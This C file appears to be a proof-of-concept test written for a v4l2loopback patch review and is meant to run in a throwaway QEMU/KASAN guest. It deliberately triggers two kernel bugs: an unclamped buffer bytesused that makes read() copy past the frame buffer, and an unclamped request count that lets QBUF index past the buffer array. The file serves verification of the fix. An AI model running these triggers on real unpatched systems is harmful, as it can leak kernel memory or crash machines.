// poc.c - targeted pre/post checks for the v4l2loopback patch review.
// Runs ONLY inside the throwaway QEMU/KASAN guest.
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <unistd.h>
#include <linux/videodev2.h>

#define OUT V4L2_BUF_TYPE_VIDEO_OUTPUT
#define CID_TIMEOUT_IMAGE_IO ((V4L2_CID_USER_BASE | 0xf000) + 3)

static int xioctl(int fd, unsigned long req, void *arg)
{
	int r;

	do
		r = ioctl(fd, req, arg);
	while (r < 0 && errno == EINTR);
	return r < 0 ? -errno : r;
}

static int set_fmt(int fd, uint32_t fourcc, uint32_t w, uint32_t h)
{
	struct v4l2_format f;

	memset(&f, 0, sizeof(f));
	f.type = OUT;
	f.fmt.pix.width = w;
	f.fmt.pix.height = h;
	f.fmt.pix.pixelformat = fourcc;
	f.fmt.pix.field = V4L2_FIELD_NONE;
	return xioctl(fd, VIDIOC_S_FMT, &f);
}

static int reqbufs(int fd, uint32_t count, uint32_t *got)
{
	struct v4l2_requestbuffers rb;
	int r;

	memset(&rb, 0, sizeof(rb));
	rb.count = count;
	rb.type = OUT;
	rb.memory = V4L2_MEMORY_MMAP;
	r = xioctl(fd, VIDIOC_REQBUFS, &rb);
	if (got)
		*got = rb.count;
	return r;
}

static int qbuf(int fd, uint32_t idx, uint32_t bytesused)
{
	struct v4l2_buffer b;

	memset(&b, 0, sizeof(b));
	b.type = OUT;
	b.memory = V4L2_MEMORY_MMAP;
	b.index = idx;
	b.bytesused = bytesused;
	return xioctl(fd, VIDIOC_QBUF, &b);
}

/* Hunks 15/24/32: user bytesused stored unclamped when the format has no fixed
 * sizeimage; read() then copies bytesused bytes past the frame buffer. */
static int t_bytesused(const char *dev, int use_mjpeg)
{
	uint32_t got = 0, huge = 64u << 20;
	struct v4l2_buffer b;
	int fw, fr, r, type = OUT;
	ssize_t n;
	char *dst;
	void *p;

	fw = open(dev, O_RDWR);
	if (use_mjpeg)
		set_fmt(fw, V4L2_PIX_FMT_MJPEG, 640, 480);
	r = reqbufs(fw, 2, &got);
	memset(&b, 0, sizeof(b));
	b.type = OUT;
	b.memory = V4L2_MEMORY_MMAP;
	xioctl(fw, VIDIOC_QUERYBUF, &b);
	p = mmap(NULL, b.length, PROT_READ | PROT_WRITE, MAP_SHARED, fw,
		 b.m.offset);
	xioctl(fw, VIDIOC_STREAMON, &type);
	r = qbuf(fw, 0, huge);
	r |= qbuf(fw, 1, huge);
	printf("  writer: %s REQBUFS=%u buffer.length=%u QBUF(bytesused=%u) -> %d\n",
	       use_mjpeg ? "MJPEG" : "default-format", got, b.length, huge, r);
	fr = open(dev, O_RDWR | O_NONBLOCK);
	dst = malloc(huge);
	n = read(fr, dst, huge);
	printf("  reader: read(%u) -> %zd (%s); buffer.length=%u\n", huge, n,
	       n < 0 ? strerror(errno) : "ok", b.length);
	for (unsigned i = 0; i < 2; i++) {
		struct v4l2_buffer q;
		memset(&q, 0, sizeof(q));
		q.type = OUT; q.memory = V4L2_MEMORY_MMAP; q.index = i;
		int r1 = xioctl(fw, VIDIOC_QUERYBUF, &q);
		printf("  writer QUERYBUF(%u) -> %d bytesused=%u length=%u\n", i, r1, q.bytesused, q.length);
		memset(&q, 0, sizeof(q));
		q.type = V4L2_BUF_TYPE_VIDEO_CAPTURE; q.memory = V4L2_MEMORY_MMAP; q.index = i;
		r1 = xioctl(fr, VIDIOC_QUERYBUF, &q);
		printf("  reader QUERYBUF(%u) -> %d bytesused=%u length=%u\n", i, r1, q.bytesused, q.length);
	}
	close(fr);
	munmap(p, b.length);
	close(fw);
	free(dst);
	return n > (ssize_t)b.length;
}

/* Hunks 11-13 (upstream v0.15.4 3c7ad2d): a timeout-buffer opener's REQBUFS
 * stored req_count unclamped; QBUF then indexes dev->buffers[] out of bounds. */
static int t_reqbufs_timeout(const char *dev)
{
	struct v4l2_control c = { .id = CID_TIMEOUT_IMAGE_IO, .value = 1 };
	uint32_t got1 = 0, got2 = 0;
	int fw, ft, r1, r2, rq;

	fw = open(dev, O_RDWR);
	set_fmt(fw, V4L2_PIX_FMT_YUYV, 640, 480);
	reqbufs(fw, 2, NULL);
	xioctl(fw, VIDIOC_S_CTRL, &c);
	ft = open(dev, O_RDWR); /* becomes the timeout-image opener */
	r1 = reqbufs(ft, 1, &got1);
	r2 = reqbufs(ft, 0x10000, &got2);
	rq = qbuf(ft, 5000, 0);
	printf("  timeout opener: REQBUFS(1)=%d count=%u  REQBUFS(65536)=%d count=%u  QBUF(index=5000) -> %d\n",
	       r1, got1, r2, got2, rq);
	reqbufs(ft, 0, NULL);
	close(ft);
	reqbufs(fw, 0, NULL);
	close(fw);
	return got2 > 32 || rq == 0;
}

int main(int argc, char **argv)
{
	int bad;

	setvbuf(stdout, NULL, _IOLBF, 0);
	if (argc != 3)
		return fprintf(stderr, "usage: %s /dev/videoN reqbufs|bytes-default|bytes-mjpeg\n", argv[0]), 2;
	if (!strcmp(argv[2], "reqbufs"))
		bad = t_reqbufs_timeout(argv[1]);
	else if (!strcmp(argv[2], "bytes-default"))
		bad = t_bytesused(argv[1], 0);
	else
		bad = t_bytesused(argv[1], 1);
	printf("POC %s: %s\n", argv[2], bad ? "BUG REACHED (pre-fix behaviour)" : "no out-of-bounds index/length accepted");
	return bad;
}
